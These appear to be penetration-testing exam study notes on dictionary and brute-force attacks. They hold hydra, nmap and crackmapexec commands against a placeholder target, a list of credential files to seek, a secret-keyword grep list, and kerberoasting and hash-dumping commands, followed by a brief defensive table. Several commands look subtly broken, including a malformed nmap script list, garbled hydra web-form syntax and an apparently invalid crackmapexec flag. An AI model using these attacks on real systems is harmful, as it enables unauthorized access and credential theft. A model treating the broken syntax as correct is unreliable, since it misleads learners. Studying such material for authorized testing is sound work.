```markdown
---
tags:
  - cpts
  - penetration-testing
  - dictionary-brute-force
date: "2023-11-07"
status: complete
difficulty: intermediate
---

# Dictionary & Brute Force Attacks

> **🎯 Objective:** Understand and execute dictionary and brute force attacks to identify weak credentials.

---

## 📋 Overview

Dictionary and brute force attacks are methods used to crack passwords by systematically trying a large number of password candidates. These techniques are commonly employed against authentication mechanisms like SSH, RDP, and web applications.

**Key Concepts:**
- Dictionary attack
- Brute force attack
- Credential stuffing
- Password spraying

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV --script=ftp-brute,ssh2-brute http[s]-brute <TARGET_IP>
```

### Service-Specific Enumeration
```bash
hydra -L users.txt -P rockyou.txt ssh://<TARGET_IP>:22
crackmapexec smb <TARGET_IP> -u users.txt -p passwords.txt --shares
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak passwords | Unauthorized access to systems and services | High |
| Default credentials in use | Immediate compromise of critical systems | Critical |
| Insecure password storage | Exposure of sensitive data | Medium |

### Misconfiguration Checklist
- [ ] Use of default or weak passwords
- [ ] Lack of account lockout policies
- [ ] Exposed administrative interfaces without proper authentication

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SSH Dictionary Attack
```bash
hydra -L users.txt -P rockyou.txt ssh://<TARGET_IP>:22
```

### Attack Vector 2: SMB Brute Force
```bash
crackmapexec smb <TARGET_IP> -u users.txt -p passwords.txt --shares
```

### Attack Vector 3: Web Application Password Spraying
```bash
hydra -L users.txt -P rockyou.txt http[s]://<TARGET_IP>/login.php POST /path/to/login=login HTTP/1.0
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
sudo -l
find / -type f -perm -4000 -exec ls -ld {} \;
```

### Persistence & Lateral Movement
```bash
crackmapexec smb <TARGET_IP> -u compromised_user -p compromised_password --get-userhashes
crackmapexec smb <TARGET_IP> -d domain.local -u compromised_user -p compromised_password --kerberoast
```

---

## 🗺️ Exam Mental Model

```text
Dictionary & Brute Force Attacks -> Reconnaissance -> Enumeration -> Vulnerability Identification -> Exploitation -> Post-Exploitation
```

> [!SUCCESS] Dictionary & Brute Force Rule of Thumb
> Always start with a dictionary attack before resorting to brute force due to efficiency.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Weak passwords | Intrusion detection systems (IDS) monitoring for failed login attempts | Enforce strong password policies and multi-factor authentication |
| Default credentials in use | Regular audits of system configurations | Change default credentials during installation |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Dictionary attacks are more efficient than brute force but require a good wordlist.
> 2. Brute force attacks can be time-consuming and may trigger account lockouts or rate limiting.
> 3. Use tools like Hydra, CrackMapExec for automated dictionary and brute force attacks.

---

## 🔗 Related Topics

- [[Authentication Mechanisms]]
- [[Password Cracking Techniques]]
- [[Account Lockout Policies]]

---

## 🧪 Practice

- [ ] HTB Room: Dictionary & Brute Force
- [ ] CTF Challenge: Password Spraying
- [ ] Reproduce exploit manually without tools
```